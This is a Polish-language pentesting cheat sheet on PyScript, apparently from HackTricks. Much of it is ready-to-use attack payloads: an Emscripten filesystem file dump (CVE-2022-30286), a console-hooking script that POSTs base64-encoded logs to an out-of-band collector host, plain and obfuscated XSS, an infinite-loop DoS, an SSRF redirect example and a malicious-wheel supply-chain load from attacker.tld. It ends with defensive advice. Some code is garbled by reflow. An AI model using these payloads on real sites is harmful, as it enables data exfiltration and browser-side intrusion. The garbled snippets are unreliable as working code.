# Pyscript

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="przewodnik-po-pentestingu-pyscript"></span><span class="translation-source-anchor" id="pyscript-pentesting-guide"></span>Przewodnik po testach penetracyjnych PyScript

PyScript to nowy framework opracowany w celu integracji Pythona z HTML, dzięki czemu można go używać razem z HTML. W tej ściągawce dowiesz się, jak używać PyScript do testów penetracyjnych.

### <span class="translation-source-anchor" id="zrzucanie--pobieranie-plików-z-wirtualnego-systemu-plików-pamięci-emscripten"></span><span class="translation-source-anchor" id="dumping--retrieving-files-from-the-emscripten-virtual-memory-filesystem"></span>Zrzucanie / pobieranie plików z wirtualnego systemu plików Emscripten:

`CVE ID: CVE-2022-30286`.<sup>[[3]](#references)[[7]](#references)</sup>\
\
Kod:

```html
<py-script>
  with open('/lib/python3.10/site-packages/_pyodide/_base.py', 'r') as fin: out
  = fin.read() print(out)
</py-script>
```

Wynik:

![Przewodnik po pentestingu PyScript - Zrzucanie / pobieranie plików z wirtualnego systemu plików pamięci Emscripten: = fin.read() print(out)](https://user-images.githubusercontent.com/66295316/166847974-978c4e23-05fa-402f-884a-38d91329bac3.png)

### <span class="translation-source-anchor" id="oob-data-exfiltration-wirtualnego-systemu-plików-emscripten-monitorowanie-konsoli"></span><span class="translation-source-anchor" id="oob-data-exfiltration-of-the-emscripten-virtual-memory-filesystem-console-monitoring"></span>[Eksfiltracja danych poza pasmem z wirtualnego systemu plików pamięci Emscripten (monitorowanie konsoli)](https://github.com/s/jcd3T19P0M8QRnU1KRDk/~/changes/Wn2j4r8jnHsV8mBiqPk5/blogs/the-art-of-vulnerability-chaining-pyscript)

`CVE ID: CVE-2022-30286`.<sup>[[3]](#references)[[7]](#references)</sup>\
\
Kod:

```html
<py-script>
  x = "CyberGuy" if x == "CyberGuy": with
  open('/lib/python3.10/asyncio/tasks.py') as output: contents = output.read()
  print(contents) print('
  <script>
    console.pylog = console.log
    console.logs = []
    console.log = function () {
      console.logs.push(Array.from(arguments))
      console.pylog.apply(console, arguments)
      fetch("http://9hrr8wowgvdxvlel2gtmqbspigo8cx.oastify.com/", {
        method: "POST",
        headers: { "Content-Type": "text/plain;charset=utf-8" },
        body: JSON.stringify({ content: btoa(console.logs) }),
      })
    }
  </script>
  ')
</py-script>
```

Wynik:

![Zrzucanie / pobieranie plików z wirtualnego systemu plików w pamięci Emscriptena — eksfiltracja danych poza pasmem z wirtualnego systemu plików w pamięci Emscriptena (monitorowanie konsoli): Cross Site Scripting...](https://user-images.githubusercontent.com/66295316/166848198-49f71ccb-73cf-476b-b8f3-139e6371c432.png)

### <span class="translation-source-anchor" id="cross-site-scripting-ordinary"></span>Cross Site Scripting (zwykły)

Kod:

```python
<py-script>
        print("<img src=x onerror='alert(document.domain)'>")
</py-script>
```

Wynik:

![Eksfiltracja danych OOB z wirtualnego systemu plików pamięci Emscripten (monitorowanie konsoli) - Cross Site Scripting (zwykły): Cross Site Scripting (zaciemniony kod Pythona)](https://user-images.githubusercontent.com/66295316/166848393-e835cf6b-992e-4429-ad66-bc54b98de5cf.png)

### <span class="translation-source-anchor" id="cross-site-scripting-python-obfuscated"></span>Cross Site Scripting (zaciemniony kod Pythona)

Kod:

```python
<py-script>
sur = "\u0027al";fur = "e";rt = "rt"
p = "\x22x$$\x22\x29\u0027\x3E"
s = "\x28";pic = "\x3Cim";pa = "g";so = "sr"
e = "c\u003d";q = "x"
y = "o";m = "ner";z = "ror\u003d"

print(pic+pa+" "+so+e+q+" "+y+m+z+sur+fur+rt+s+p)
</py-script>
```

Wynik:

![Cross Site Scripting (zwykły) - Cross Site Scripting (zaciemniony kod w Pythonie): print(pic+pa+" "+so+e+q+" "+y+m+z+sur+fur+rt+s+p)](https://user-images.githubusercontent.com/66295316/166848370-d981c94a-ee05-42a8-afb8-ccc4fc9f97a0.png)

### <span class="translation-source-anchor" id="cross-site-scripting-javascript-obfuscation"></span>Cross Site Scripting (zaciemnianie kodu JavaScript)

Kod:

```html
<py-script>
  prinht(""
  <script>
    var _0x3675bf = _0x5cf5
    function _0x5cf5(_0xced4e9, _0x1ae724) {
      var _0x599cad = _0x599c()
      return (
        (_0x5cf5 = function (_0x5cf5d2, _0x6f919d) {
          _0x5cf5d2 = _0x5cf5d2 - 0x94
          var _0x14caa7 = _0x599cad[_0x5cf5d2]
          return _0x14caa7
        }),
        _0x5cf5(_0xced4e9, _0x1ae724)
      )
    }
    ;(function (_0x5ad362, _0x98a567) {
      var _0x459bc5 = _0x5cf5,
        _0x454121 = _0x5ad362()
      while (!![]) {
        try {
          var _0x168170 =
            (-parseInt(_0x459bc5(0x9e)) / 0x1) *
              (parseInt(_0x459bc5(0x95)) / 0x2) +
            (parseInt(_0x459bc5(0x97)) / 0x3) *
              (-parseInt(_0x459bc5(0x9c)) / 0x4) +
            -parseInt(_0x459bc5(0x99)) / 0x5 +
            (-parseInt(_0x459bc5(0x9f)) / 0x6) *
              (parseInt(_0x459bc5(0x9d)) / 0x7) +
            (-parseInt(_0x459bc5(0x9b)) / 0x8) *
              (-parseInt(_0x459bc5(0x9a)) / 0x9) +
            -parseInt(_0x459bc5(0x94)) / 0xa +
            (parseInt(_0x459bc5(0x98)) / 0xb) *
              (parseInt(_0x459bc5(0x96)) / 0xc)
          if (_0x168170 === _0x98a567) break
          else _0x454121["push"](_0x454121["shift"]())
        } catch (_0x5baa73) {
          _0x454121["push"](_0x454121["shift"]())
        }
      }
    })(_0x599c, 0x28895),
      prompt(document[_0x3675bf(0xa0)])
    function _0x599c() {
      var _0x34a15f = [
        "15170376Sgmhnu",
        "589203pPKatg",
        "11BaafMZ",
        "445905MAsUXq",
        "432bhVZQo",
        "14792bfmdlY",
        "4FKyEje",
        "92890jvCozd",
        "36031bizdfX",
        "114QrRNWp",
        "domain",
        "3249220MUVofX",
        "18cpppdr",
      ]
      _0x599c = function () {
        return _0x34a15f
      }
      return _0x599c()
    }
  </script>
  "")
</py-script>
```

Resultat:

![Cross Site Scripting (zaciemniony Python) - Cross Site Scripting (zaciemnianie JavaScript): atak DoS (pętla nieskończona)](https://user-images.githubusercontent.com/66295316/166848442-2aece7aa-47b5-4ee7-8d1d-0bf981ba57b8.png)

### <span class="translation-source-anchor" id="dos-attack-pętla-nieskończona"></span><span class="translation-source-anchor" id="dos-attack-infinity-loop"></span>Atak DoS (pętla nieskończona)

Kod:

```html
<py-script>
  while True:
  print("&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;")
</py-script>
```

Wynik:

![Cross Site Scripting (zaciemnianie kodu JavaScript) — atak DoS (pętla nieskończona):...](https://user-images.githubusercontent.com/66295316/166848534-3e76b233-a95d-4cab-bb2c-42dbd764fefa.png)

---

## <span class="translation-source-anchor" id="nowe-luki-i-techniki-2023-2025"></span><span class="translation-source-anchor" id="new-vulnerabilities--techniques-2023-2025"></span>Nowe podatności i techniki (2023-2025)

### <span class="translation-source-anchor" id="server-side-request-forgery-przez-niekontrolowane-przekierowania-cve-2025-50182"></span><span class="translation-source-anchor" id="server-side-request-forgery-via-uncontrolled-redirects-cve-2025-50182"></span>Server-Side Request Forgery za pośrednictwem niekontrolowanych przekierowań (CVE-2025-50182)

`urllib3 >= 2.2.0, < 2.5.0` ignoruje parametry żądania `redirect` i `retries`, gdy używany jest mechanizm komunikacji przeglądarkowej Pyodide. Jeśli atakujący może wpływać na docelowe adresy URL, kod może podążać za przekierowaniami między domenami, nawet gdy żąda od urllib3 ich wyłączenia, co osłabia zabezpieczenia przed SSRF.<sup>[[1]](#references)[[4]](#references)</sup>

```html
<script type="py">
import urllib3
http = urllib3.PoolManager()
r = http.request(
    "GET",
    "https://evil.example/302",
    retries=False,
    redirect=False,
)  # ignored by affected Pyodide/browser runtimes
print(r.status, r.url)
</script>
```

Zaktualizuj do `urllib3 >= 2.5.0` dla Node.js, ale nie polegaj na urllib3 przy wyłączaniu przekierowań w przeglądarkach; zamiast tego sprawdzaj docelowe adresy lub ograniczaj je do listy dozwolonych przed wysłaniem żądań.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="arbitrary-package-loading--supply-chain-attacks"></span>Ładowanie dowolnych pakietów i ataki na łańcuch dostaw

Konfiguracja Pyodide w PyScript akceptuje dowolne adresy URL plików wheel w `packages`; jeśli atakujący może zmodyfikować tę konfigurację lub wstrzyknąć własną, późniejszy import może uruchomić kod Pythona kontrolowany przez atakującego w przeglądarce ofiary.<sup>[[5]](#references)[[6]](#references)</sup>

```html
<py-config>
packages = ["https://attacker.tld/payload-0.0.1-py3-none-any.whl"]
</py-config>
<script type="py">
import payload  # executes attacker-controlled code at import
</script>
```

Pyodide może instalować pakiety wheel zawierające wyłącznie kod Pythona z dowolnych adresów URL, bez kompilowania pakietu do WebAssembly.<sup>[[6]](#references)</sup> Zachowaj kontrolę dewelopera nad tą konfiguracją, ogranicz dozwolone pakiety do dokładnie określonych nazw lub adresów URL oraz weryfikuj skróty zdalnych plików wheel podczas budowania lub wdrażania.

### <span class="translation-source-anchor" id="zmiany-dotyczące-sanityzacji-danych-wyjściowych-2023"></span><span class="translation-source-anchor" id="output-sanitisation-changes-2023"></span>Zmiany w sanitizacji danych wyjściowych (2023+)

* W implementacji 2022.05.1 używanej w starszych przykładach `print()` zapisuje dane wyjściowe `text/plain` bez escapowania HTML, przez co jest podatny na XSS.<sup>[[8]](#references)</sup>
* Obecny pomocniczy `display()` **domyślnie escapuje HTML** w zwykłych ciągach znaków; surowy kod HTML trzeba opakować w `pyscript.HTML()`.<sup>[[2]](#references)</sup>

```python
from pyscript import display, HTML

display("<b>escaped</b>")          # renders literally

display(HTML("<b>not-escaped</b>")) # executes as HTML -> potential XSS if untrusted
```

Używaj `display()` do obsługi niezaufanych danych wejściowych i nie przekazuj niezaufanych ciągów do `HTML()`.<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="najlepsze-praktyki-obronne"></span><span class="translation-source-anchor" id="defensive-best-practices"></span>Dobre praktyki w zakresie zabezpieczeń

* **Aktualizuj pakiety** – używaj `urllib3 >= 2.5.0` w Node.js i osobno sprawdzaj założenia dotyczące przekierowań w przeglądarce.<sup>[[4]](#references)</sup>
* **Ogranicz źródła pakietów** – stosuj listę dozwolonych nazw pakietów PyPI lub dokładnych zaufanych adresów URL oraz weryfikuj sumy kontrolne zdalnych pakietów wheel podczas budowania lub wdrażania.<sup>[[5]](#references)[[6]](#references)</sup>
* **Wzmocnij Content Security Policy** – zabroń wykonywania JavaScriptu osadzonego bezpośrednio w kodzie strony (`script-src 'self' 'sha256-…'`), aby wstrzyknięte bloki `<script>` nie mogły się wykonać.
* **Zabroń tagów `<py-script>` / `<script type="py">` dostarczanych przez użytkowników** – oczyszczaj HTML po stronie serwera przed wyświetleniem go innym użytkownikom.
* **Izoluj workery** – jeśli nie potrzebujesz synchronicznego dostępu workerów do DOM, włącz flagę `sync_main_only`, aby uniknąć `SharedArrayBuffer` i związanych z nim wymagań dotyczących nagłówków CORS.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [NVD – CVE-2025-50182](https://nvd.nist.gov/vuln/detail/CVE-2025-50182)
- [2] [Dokumentacja funkcji wbudowanych PyScript – `display` i `HTML`](https://docs.pyscript.net/2024.6.1/user-guide/builtins/)
- [3] [Cyber Guy - Sztuka łączenia podatności (PyScript)](https://cyber-guy.gitbook.io/cyber-guy/blogs/the-art-of-vulnerability-chaining-pyscript)
- [4] [Komunikat bezpieczeństwa urllib3 – CVE-2025-50182](https://github.com/urllib3/urllib3/security/advisories/GHSA-48p4-8xcf-vxj5)
- [5] [Dokumentacja konfiguracji PyScript – pakiety i `sync_main_only`](https://docs.pyscript.net/2026.7.3/user-guide/configuration/)
- [6] [Pyodide – Ładowanie pakietów](https://pyodide.org/en/stable/usage/loading-packages.html)
- [7] [NVD – CVE-2022-30286](https://nvd.nist.gov/vuln/detail/CVE-2022-30286)
- [8] [Implementacja `pyscript.py` w PyScript 2022.05.1](https://github.com/pyscript/pyscript/blob/2022.05.1/pyscriptjs/src/pyscript.py)

{{#include ../../banners/hacktricks-training.md}}
